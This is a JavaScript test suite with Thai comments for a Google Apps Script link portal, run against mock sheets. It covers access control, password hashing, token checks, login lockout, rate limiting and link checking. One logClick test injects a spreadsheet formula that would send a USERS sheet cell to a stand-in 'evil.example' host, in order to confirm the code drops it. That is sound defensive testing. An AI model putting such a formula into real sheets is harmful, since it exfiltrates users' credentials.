#!/usr/bin/env node
/**
 * tests/core.test.js — ทดสอบตรรกะสำคัญของ Code.gs ด้วยชีตจำลอง (ไม่ต้องติดตั้งอะไรเพิ่ม, ไม่ต้องใช้บัญชี Google)
 * รัน: node tests/core.test.js     (ไฟล์นี้ไม่ถูกส่งขึ้น Apps Script — .claspignore อนุญาตเฉพาะไฟล์ที่ระบุ)
 * ครอบคลุม: สิทธิ์เห็นลิงก์ · วันเริ่ม/สิ้นสุด · แฮชรหัสผ่าน (รูปแบบเก่า→ใหม่) · โทเคนผูกกับรหัสผ่าน · ล็อกอินล็อกต่ออุปกรณ์
 *           logClick (ไม่เชื่อชื่อจากผู้เรียก) + จำกัดอัตรา · ล้าง DEVICES · ซ่อมชีตในล็อก · ตรวจลิงก์เป็นชุด/จำกัดเวลา
 */
const fs = require('fs'), vm = require('vm'), path = require('path'), crypto = require('crypto'), assert = require('assert');
const SRC = fs.readFileSync(path.join(__dirname, '..', 'Code.gs'), 'utf8');
let passed = 0;
const ok = (c, m) => { assert.ok(c, m); passed++; };
const eq = (a, b, m) => { assert.strictEqual(JSON.stringify(a), JSON.stringify(b), m); passed++; }; // เทียบผ่าน JSON (ข้ามขอบเขต vm)

// ---------- ชีตจำลอง ----------
class Range {
  constructor(sh, r, c, nr, nc) { Object.assign(this, { sh, r, c, nr, nc }); }
  getValues() { const o = []; for (let i = 0; i < this.nr; i++) { const row = []; for (let j = 0; j < this.nc; j++) { const v = (this.sh.rows[this.r - 1 + i] || [])[this.c - 1 + j]; row.push(v === undefined ? '' : v); } o.push(row); } return o; }
  getDisplayValues() { return this.getValues().map(r => r.map(v => v instanceof Date ? v.toISOString().slice(0, 10) : String(v))); }
  getValue() { return this.getValues()[0][0]; }
  setValues(vs) { vs.forEach((row, i) => row.forEach((v, j) => this.sh.set(this.r + i, this.c + j, v))); return this; }
  setValue(v) { this.sh.set(this.r, this.c, v); return this; }
  setNumberFormat() { return this; } setFontWeight() { return this; } setNote() { return this; }
}
class Sheet {
  constructor(rows) { this.rows = rows || []; }
  set(r, c, v) { while (this.rows.length < r) this.rows.push([]); const row = this.rows[r - 1]; while (row.length < c) row.push(''); row[c - 1] = v; }
  getLastRow() { return this.rows.length; }
  getMaxColumns() { return 30; } getLastColumn() { return Math.max(0, ...this.rows.map(r => r.length)); }
  getRange(a, b, c, d) {
    if (typeof a === 'string') { const m = /^([A-Z])(\d+)(?::([A-Z])(\d+))?$/.exec(a), c1 = m[1].charCodeAt(0) - 64; return new Range(this, Number(m[2]), c1, m[4] ? Number(m[4]) - Number(m[2]) + 1 : 1, m[3] ? m[3].charCodeAt(0) - 64 - c1 + 1 : 1); }
    return new Range(this, a, b, c || 1, d || 1);
  }
  getDataRange() { return new Range(this, 1, 1, this.rows.length, this.getLastColumn()); }
  appendRow(r) { this.rows.push(r.slice()); }
  deleteRows(at, n) { this.rows.splice(at - 1, n); }
  deleteRow(at) { this.rows.splice(at - 1, 1); }
  setFrozenRows() {} setColumnWidths() {} setColumnWidth() {}
}

// ---------- สภาพแวดล้อม Apps Script จำลอง ----------
function env(opts = {}) {
  const S = { now: opts.now || Date.UTC(2026, 11, 9, 3, 0), sheets: {}, cache: {}, props: {}, lockCalls: 0, fetchAllCalls: 0, fetchCalls: 0 };
  const sb = b => Buffer.from(b.map(x => x & 255));
  const tosigned = buf => [...buf].map(x => x > 127 ? x - 256 : x);
  class D extends Date { constructor(...a) { a.length ? super(...a) : super(S.now); } static now() { return S.now; } }
  const ctx = {
    console, JSON, Math, Array, Object, String, Number, Set, RegExp, Error, parseInt, parseFloat, isNaN, Date: D, S,
    Utilities: {
      DigestAlgorithm: { SHA_256: 'sha256' }, Charset: { UTF_8: 'utf8' },
      computeDigest: (alg, input) => tosigned(crypto.createHash('sha256').update(typeof input === 'string' ? Buffer.from(input, 'utf8') : sb(input)).digest()),
      newBlob: s => ({ getBytes: () => tosigned(Buffer.from(String(s), 'utf8')) }),
      getUuid: () => crypto.randomUUID(),
      formatDate: (d, tz, f) => new Date(d.getTime() + 7 * 3600e3).toISOString().slice(0, f === 'yyyy-MM-dd' ? 10 : 16).replace('T', ' ')
    },
    CacheService: { getScriptCache: () => ({
      get: k => (k in S.cache ? S.cache[k] : null), put: (k, v) => { S.cache[k] = String(v); }, remove: k => { delete S.cache[k]; },
      getAll: ks => { const o = {}; ks.forEach(k => { if (k in S.cache) o[k] = S.cache[k]; }); return o; }, putAll: o => Object.assign(S.cache, o), removeAll: ks => ks.forEach(k => delete S.cache[k]) }) },
    PropertiesService: { getScriptProperties: () => ({ getProperty: k => (k in S.props ? S.props[k] : null), setProperty: (k, v) => { S.props[k] = String(v); } }) },
    LockService: { getScriptLock: () => ({ waitLock() { S.lockCalls++; }, releaseLock() {} }) },
    SpreadsheetApp: { getActiveSpreadsheet: () => ({ getSpreadsheetTimeZone: () => 'Asia/Bangkok', getSheetByName: n => S.sheets[n] || null, insertSheet: n => (S.sheets[n] = new Sheet()) }) },
    DriveApp: { getFoldersByName: () => { const fs = opts.driveFiles || []; return { hasNext: () => opts.driveFolder !== false, next: () => ({ getFiles: () => { let i = 0; return { hasNext: () => i < fs.length, next: () => fs[i++] }; } }) }; } },
    UrlFetchApp: { fetchAll: reqs => { S.fetchAllCalls++; S.now += (opts.fetchAllMs || 0); if (opts.fetchAllThrows && opts.fetchAllThrows(reqs)) throw new Error('DNS error'); return reqs.map(r => ({ getResponseCode: () => (opts.code ? opts.code(r.url) : 200) })); },
                  fetch: u => { S.fetchCalls++; if (/dead\.example/.test(u)) throw new Error('DNS error'); return { getResponseCode: () => (opts.code ? opts.code(u) : 200) }; } }
  };
  vm.createContext(ctx); vm.runInContext(SRC, ctx, { filename: 'Code.gs' });
  const run = code => vm.runInContext(code, ctx);
  return { S, ctx, run };
}
const legacy = (pw, salt) => 'sha256$' + salt + '$' + crypto.createHash('sha256').update(salt + ':' + pw).digest('hex');
const DEV1 = 'a'.repeat(24), DEV2 = 'b'.repeat(24);

// ---------- สิทธิ์เห็นลิงก์ ----------
{ const { run } = env();
  const can = (it, who) => run('canSee_(' + JSON.stringify(it) + ',' + JSON.stringify(who) + ')');
  const staff = { admin: false, groups: ['hr'], links: ['77'] };
  ok(can({ access: '' }, null), 'ไม่ตั้ง access = ทุกคนเห็น');
  ok(!can({ access: 'login' }, null) && can({ access: 'login' }, staff), 'login: ต้องล็อกอิน');
  ok(!can({ access: 'private', id: '5' }, null), 'private: คนนอกไม่เห็น');
  ok(!can({ access: 'private', id: '5' }, staff) && can({ access: 'private', id: '77' }, staff), 'private: เห็นเฉพาะ id ที่ถูกให้สิทธิ์');
  ok(can({ access: 'HR' }, staff) && !can({ access: 'IT' }, staff) && can({ access: 'IT' }, { admin: true, groups: [] }), 'กลุ่ม/ผู้ดูแล');
}
// ---------- วันเริ่ม/สิ้นสุด (เขตเวลาไทย) ----------
{ const bk = (d, h, m) => Date.UTC(2026, 11, d, h - 7, m);
  let e = env({ now: bk(10, 6, 0) });
  ok(e.run("isLive_({start:'2026-12-10'})"), 'ถึงวันเริ่มแล้วเห็นตั้งแต่ 00:00 เวลาไทย');
  ok(!e.run("isLive_({start:'2026-12-11'})"), 'ยังไม่ถึงวันเริ่ม');
  e = env({ now: bk(10, 5, 0) }); ok(!e.run("isLive_({end:'2026-12-09'})"), 'พ้นวันสิ้นสุดแล้วหายทันทีที่ 00:00');
  e = env({ now: bk(9, 23, 59) }); ok(e.run("isLive_({end:'2026-12-09'})"), 'นาทีสุดท้ายของวันสิ้นสุดยังเห็น');
  ok(e.run("isLive_({start:'x'})") && !e.run("isLive_({active:'FALSE'})"), 'วันที่เพี้ยนถูกข้าม / active=FALSE ซ่อน');
}
// ---------- แฮชรหัสผ่าน ----------
{ const { run } = env();
  const h = run("hashPw_('secret1')"); ok(/^s2\$400\$[0-9a-f]{16}\$[0-9a-f]{64}$/.test(h), 'รูปแบบใหม่: ' + h);
  ok(run(`pwOk_('${h}','secret1')`) && !run(`pwOk_('${h}','secret2')`), 'รหัสถูก/ผิด');
  const old = legacy('oldpw1', '0123456789abcdef'); ok(run(`isHashed_('${old}')`) && run(`pwOk_('${old}','oldpw1')`) && !run(`pwOk_('${old}','x')`), 'แฮชรอบเดียวแบบเก่ายังล็อกอินได้');
  ok(!run("isHashed_('plain')") && run("pwOk_('plain','plain')") && !run("pwOk_('','')"), 'รหัสข้อความธรรมดา (ยังไม่แปลง) ยังใช้ได้ แต่ค่าว่างใช้ไม่ได้');
  ok(run("hashPw_('a','0123456789abcdef')") === run("hashPw_('a','0123456789abcdef')") && run("hashPw_('a','0123456789abcdef')") !== run("hashPw_('b','0123456789abcdef')"), 'แฮชเดิมซ้ำได้ผลเท่าเดิม');
}
// ---------- ล็อกอิน / โทเคนผูกกับรหัสผ่าน ----------
function authEnv(o) {
  const e = env(o), { S } = e;
  S.sheets.custom = new Sheet([['user', 'password'], ['admin', legacy('adminpw1', '1111111111111111')]]);
  S.sheets.USERS = new Sheet([['user', 'password', 'groups', 'name', 'active', 'links'], ['staff', 'plain12', 'HR', 'พนักงาน', 'TRUE', ''], ['off', 'plain12', '', 'ปิด', 'FALSE', '']]);
  return e;
}
{ const { S, run } = authEnv();
  let r = run(`login('admin','adminpw1','${DEV1}')`); ok(r.success && r.admin && r.token, 'admin ล็อกอินด้วยแฮชแบบเก่า');
  ok(/^s2\$/.test(S.sheets.custom.rows[1][1]), 'แฮชในชีตถูกแปลงเป็นรูปแบบใหม่');
  ok(run(`who_('${r.token}')`).admin === true, 'โทเคนใช้ได้หลังแปลงแฮช (ลายนิ้วมือตรงกับค่าใหม่)');
  const r2 = run(`login('admin','adminpw1','${DEV1}')`); ok(r2.success, 'ล็อกอินซ้ำด้วยแฮชใหม่');
  S.sheets.custom.rows[1][1] = run("hashPw_('changed99')"); // เปลี่ยนรหัสผ่าน
  ok(run(`who_('${r.token}')`) === null && run(`who_('${r2.token}')`) === null, 'เปลี่ยนรหัสผ่านแล้ว โทเคนเก่าทุกอันใช้ไม่ได้');
  assert.throws(() => run(`needAdmin_('${r.token}')`), /Unauthorized/); passed++;
}
{ const { S, run } = authEnv();
  const a = run(`login('admin','adminpw1','${DEV1}')`).token; S.sheets.custom.rows.splice(1, 1);
  ok(run(`who_('${a}')`) === null, 'ลบบัญชีผู้ดูแลแล้ว โทเคนใช้ไม่ได้');
}
{ const { S, run } = authEnv();
  const u = run(`login('staff','plain12','${DEV1}')`); ok(u.success && !u.admin, 'ผู้ใช้ทั่วไปล็อกอิน (รหัสข้อความธรรมดาถูกแปลงเป็นแฮช)');
  ok(/^s2\$/.test(S.sheets.USERS.rows[1][1]), 'รหัสของผู้ใช้ถูกแปลง');
  const w = run(`who_('${u.token}')`); eq(w.groups, ['hr'], 'กลุ่มถูกแปลงเป็นตัวพิมพ์เล็ก');
  S.sheets.USERS.rows[1][4] = 'FALSE'; ok(run(`who_('${u.token}')`) === null, 'ระงับผู้ใช้แล้วโทเคนใช้ไม่ได้');
  S.sheets.USERS.rows[1][4] = 'TRUE'; ok(run(`who_('${u.token}')`) !== null, 'เปิดใช้ใหม่ โทเคนกลับมาใช้ได้');
  S.sheets.USERS.rows[1][1] = run("hashPw_('newpass1')"); ok(run(`who_('${u.token}')`) === null, 'ผู้ดูแลตั้งรหัสใหม่ให้ผู้ใช้ โทเคนเก่าใช้ไม่ได้');
  ok(!run(`login('off','plain12','${DEV1}')`).success, 'ผู้ใช้ที่ถูกระงับล็อกอินไม่ได้');
  ok(run("who_('')") === null && run("who_('nope')") === null, 'โทเคนว่าง/ไม่รู้จัก');
  eq(S.sheets.USERS.rows[2][1], 'plain12', 'ผู้ใช้ที่ล็อกอินไม่สำเร็จไม่ถูกแก้ชีต');
}
// ---------- ล็อกอินล็อกต่ออุปกรณ์ ----------
{ const { S, run } = authEnv();
  for (let i = 0; i < 5; i++) ok(!run(`login('admin','wrong','${DEV1}')`).success, 'ผิดครั้งที่ ' + (i + 1));
  const locked = run(`login('admin','adminpw1','${DEV1}')`); ok(!locked.success && /รอ 10 นาที/.test(locked.message), 'อุปกรณ์ที่ผิดเกิน 5 ครั้งถูกล็อก แม้ใส่รหัสถูก');
  ok(run(`login('admin','adminpw1','${DEV2}')`).success, 'อุปกรณ์อื่น (เจ้าของบัญชี) ยังล็อกอินได้ — คนนอกล็อก admin ของคุณไม่ได้');
  ok(run("login('admin','wrong')").success === false && run("login('admin','adminpw1','bad-id')").success === true, 'ไม่มี/รหัสเครื่องเพี้ยน ใช้ถังรวม "x" แยกจากเครื่องจริง');
}
{ const { S, run } = authEnv();
  const known = run(`login('admin','adminpw1','${DEV1}')`); ok(known.success, 'เครื่องที่รู้จัก');
  for (let i = 0; i < 40; i++) run(`login('admin','guess${i}','${(i.toString(16).padStart(2, '0')).repeat(12)}')`); // เดาจาก 40 เครื่องไม่ซ้ำ
  ok(!run(`login('admin','adminpw1','${'cd'.repeat(12)}')`).success, 'ถูกเดาเกิน 40 ครั้ง: เครื่องใหม่ที่ไม่เคยล็อกอินถูกล็อก');
  ok(run(`login('admin','adminpw1','${DEV1}')`).success, 'แต่เครื่องที่เพิ่งล็อกอินสำเร็จยังเข้าได้');
  const audits = (S.sheets.AUDIT ? S.sheets.AUDIT.rows : []).filter(r => /เดารหัสผ่าน/.test(String(r[2]))); eq(audits.length, 1, 'บันทึก AUDIT ครั้งเดียว');
}
// ---------- logClick / จำกัดอัตรา / ล้าง DEVICES ----------
{ const { S, run } = env(); run("loadItems_=()=>[{id:'1700000000001',title:'ระบบจริง'}]; who_=()=>null;");
  run(`logClick('1700000000001','=IMPORTDATA("https://evil.example/"&USERS!B2)','')`);
  eq(S.sheets.LOG.rows[0][2], 'ระบบจริง', 'ชื่อมาจาก DATA ไม่ใช่จากผู้เรียก (สูตรถูกทิ้ง)');
  run("logClick('1700000000999','x','')"); run("logClick('=1+1','x','')"); eq(S.sheets.LOG.rows.length, 1, 'id ที่ไม่มีอยู่/ไม่ใช่ตัวเลขถูกปฏิเสธ');
  run("logClick('_view','=EVIL()','')"); eq(S.sheets.LOG.rows[1].slice(1, 3), ['_view', ''], '_view บันทึกโดยไม่มีชื่อ');
  for (let i = 0; i < 500; i++) run("logClick('_view','','')"); eq(S.sheets.LOG.rows.length, 300, 'logClick จำกัด 300/นาที');
  S.now += 61000; run("logClick('_view','','')"); eq(S.sheets.LOG.rows.length, 301, 'ขึ้นนาทีใหม่ นับใหม่');
}
{ const { S, run } = env(); S.sheets.DEVICES = new Sheet([['device', 'prefs', 'updated']]);
  for (let i = 0; i < 260; i++) run(`savePrefs('${'a'.repeat(23)}${i % 10}',{pins:[],recent:[],cat:''})`);
  ok(S.sheets.DEVICES.rows.length - 1 <= 10 && run("savePrefs('" + 'f'.repeat(24) + "',{pins:[]})") === false, 'savePrefs จำกัด 200/นาที (เกินแล้วคืน false)');
}
{ const { S, run } = env(); const old = run('new Date(' + Date.UTC(2026, 0, 1) + ')'), fresh = run('new Date(' + Date.UTC(2026, 11, 8) + ')');
  S.sheets.DEVICES = new Sheet([['device', 'prefs', 'updated'], ['1', '{}', old], ['2', '{}', old], ['3', '{}', fresh], ['4', '{}', old], ['5', '{}', fresh], ['6', '{}', old], ['7', '{}', old]]);
  run('pruneDevices_()'); eq(S.sheets.DEVICES.rows.map(r => r[0]), ['device', '3', '5'], 'ล้างแถวเก่าเกิน 180 วัน เหลือหัวตาราง + แถวใหม่');
  run('pruneDevices_()'); eq(S.sheets.DEVICES.rows.length, 3, 'ไม่มีอะไรเก่า = ไม่ลบ');
}
// ---------- ซ่อมชีต DATA ต้องทำในล็อก และทำเฉพาะเมื่อจำเป็น ----------
{ const { S, run } = env(); const H = run('DATA_HEADERS');
  const row = (id, title, tag, at) => { const r = new Array(16).fill(''); r[0] = id; r[1] = title; r[3] = 'https://x.example'; r[6] = tag; r[15] = at; return r; };
  S.sheets.DATA = new Sheet([H, row('', 'แถวที่พิมพ์เอง', '', ''), row('1700000000001', 'มีป้ายแต่ไม่มีวันที่', 'new', ''), row('1700000000002', 'ปกติ', '', '')]);
  const items = run('loadItems_()'); ok(S.lockCalls === 1, 'ซ่อมชีต: ขอล็อก 1 ครั้ง (' + S.lockCalls + ')');
  ok(items.length === 3 && items.every(i => i.id), 'แถวที่ไม่มี id ได้ id แล้ว'); ok(/^\d{4}-\d{2}-\d{2}$/.test(S.sheets.DATA.rows[2][15]), 'ป้ายได้วันที่');
  const ids = S.sheets.DATA.rows.map(r => r[0]); run('bust_()'); run('loadItems_()');
  ok(S.lockCalls === 1, 'ชีตสะอาดแล้ว: เปิดซ้ำไม่ขอล็อก'); eq(S.sheets.DATA.rows.map(r => r[0]), ids, 'id ไม่เปลี่ยนเมื่อโหลดซ้ำ (ผู้เข้าชมคนที่สองไม่สร้างชุดใหม่)');
}
// ---------- ตรวจลิงก์เป็นชุด ----------
function dataWith(S, run, n, deadAt) {
  const H = run('DATA_HEADERS'), rows = [H];
  for (let i = 0; i < n; i++) { const r = new Array(16).fill(''); r[0] = String(1700000000000 + i); r[1] = 't' + i; r[3] = i === deadAt ? 'https://dead.example/x' : 'https://ok.example/' + i; r[7] = 'TRUE'; rows.push(r); }
  S.sheets.DATA = new Sheet(rows);
}
{ const { S, run } = env({ fetchAllThrows: reqs => reqs.some(r => /dead\.example/.test(r.url)) });
  dataWith(S, run, 45, 25); const r = run('checkLinksCore_()');
  eq([r.checked, r.total, r.down], [45, 45, 1], 'ตรวจครบ 45 ลิงก์ พบเสีย 1');
  eq([S.fetchAllCalls, S.fetchCalls], [3, 20], 'ลิงก์ DNS ล้มทำให้ล้มเฉพาะชุดของมัน (20 ลิงก์) ไม่ใช่ทั้ง 45');
  eq(S.sheets.DATA.rows[26].slice(11, 13), ['', 1], 'ลิงก์เสียได้ fails=1 (ยังไม่ขึ้น down จนกว่าจะซ้ำ 2 รอบ)');
  run('checkLinksCore_()'); eq(S.sheets.DATA.rows[26].slice(11, 13), ['down', 2], 'รอบที่ 2 ขึ้น down');
}
{ const { S, run } = env({ fetchAllMs: 300000 }); dataWith(S, run, 60, -1);
  let r = run('checkLinksCore_()'); eq([r.checked, r.total], [20, 60], 'หมดเวลา: ตรวจ 1 ชุดแล้วหยุด'); eq(S.props.LC_POS, '20', 'จำตำแหน่งไว้');
  r = run('checkLinksCore_()'); eq(S.props.LC_POS, '40', 'รอบถัดไปไปต่อจากเดิม');
  r = run('checkLinksCore_()'); eq(S.props.LC_POS, '0', 'วนครบแล้วกลับต้น');
  eq(S.sheets.DATA.rows.slice(1).filter(x => x[11] === 'ok').length, 60, 'ทุกลิงก์ได้รับการตรวจในที่สุด');
}
// ---------- รวมคำขอเริ่มต้น (startup) ----------
{ const { S, run, ctx } = env();
  run("loadItems_=()=>[{id:'1700000000001',title:'A',active:'TRUE',access:''}]; who_=()=>null; readSettings_=()=>({newDays:14}); getPrefs=d=>({pins:['9']});");
  let r = run("startup('', '" + DEV1 + "', true)");
  ok(r.data && r.data.items && r.data.items.length === 1 && r.prefs.pins[0] === '9', 'startup คืนข้อมูล + ค่าที่จำในคำขอเดียว');
  eq(S.sheets.LOG.rows.length, 1, 'startup(view=true) บันทึกการเข้าชม 1 แถว');
  run("startup('', '" + DEV1 + "', false)"); run("startup('', '" + DEV1 + "')"); eq(S.sheets.LOG.rows.length, 1, 'view=false/ไม่ส่ง = ไม่บันทึก (หน้าผู้ดูแล)');
  run("startup('', '" + DEV1 + "', 'true')"); eq(S.sheets.LOG.rows.length, 1, 'view ที่ไม่ใช่ boolean true ไม่นับ');
  ok(run("Object.prototype.hasOwnProperty.call(apiMap_(), 'startup')"), 'startup อยู่ในรายการคำสั่งที่เรียกจากภายนอกได้');
}
// ---------- ล้างภาพพื้นหลังเก่า ----------
{ const mkf = (name, id) => { const f = { name, id, trashed: false, getName: () => name, getId: () => id, setTrashed(v) { f.trashed = v; } }; return f; };
  const files = [mkf('portal-bg-1.jpg', 'OLD111111111'), mkf('portal-bg-2.png', 'KEEP22222222'), mkf('mylogo.png', 'OTHER3333333'), mkf('portal-bg-3.webp', 'OLD444444444'), mkf('portal-bg-x.jpg', 'ODDNAME55555')];
  const { run } = env({ driveFiles: files });
  run("pruneBackgrounds_('https://lh3.googleusercontent.com/u/0/d/KEEP22222222')");
  eq(files.map(f => f.trashed), [true, false, false, true, false], 'ย้ายเฉพาะ portal-bg-<เลข> ที่ไม่ใช่ภาพที่ใช้อยู่ลงถังขยะ; ไฟล์อื่น/ชื่อแปลกไม่แตะ');
  files.forEach(f => (f.trashed = false)); run("pruneBackgrounds_('KEEP22222222')"); eq(files.map(f => f.trashed), [true, false, false, true, false], 'รับรหัสไฟล์ตรง ๆ ได้');
  files.forEach(f => (f.trashed = false)); run("pruneBackgrounds_('')"); eq(files.map(f => f.trashed), [true, true, false, true, false], 'ล้างภาพพื้นหลังแล้ว: ย้ายทั้งหมดของระบบนี้');
  const e2 = env({ driveFiles: files, driveFolder: false }); files.forEach(f => (f.trashed = false)); e2.run("pruneBackgrounds_('x')"); ok(files.every(f => !f.trashed), 'ไม่มีโฟลเดอร์ Portal Assets = ไม่ทำอะไร');
  const e3 = env({ driveFiles: [{ getName: () => { throw new Error('Drive ล่ม'); }, getId: () => 'x', setTrashed() {} }] }); e3.run("pruneBackgrounds_('x')"); ok(true, 'Drive ล้มเหลวไม่ทำให้พัง'); }
console.log('core tests passed:', passed);
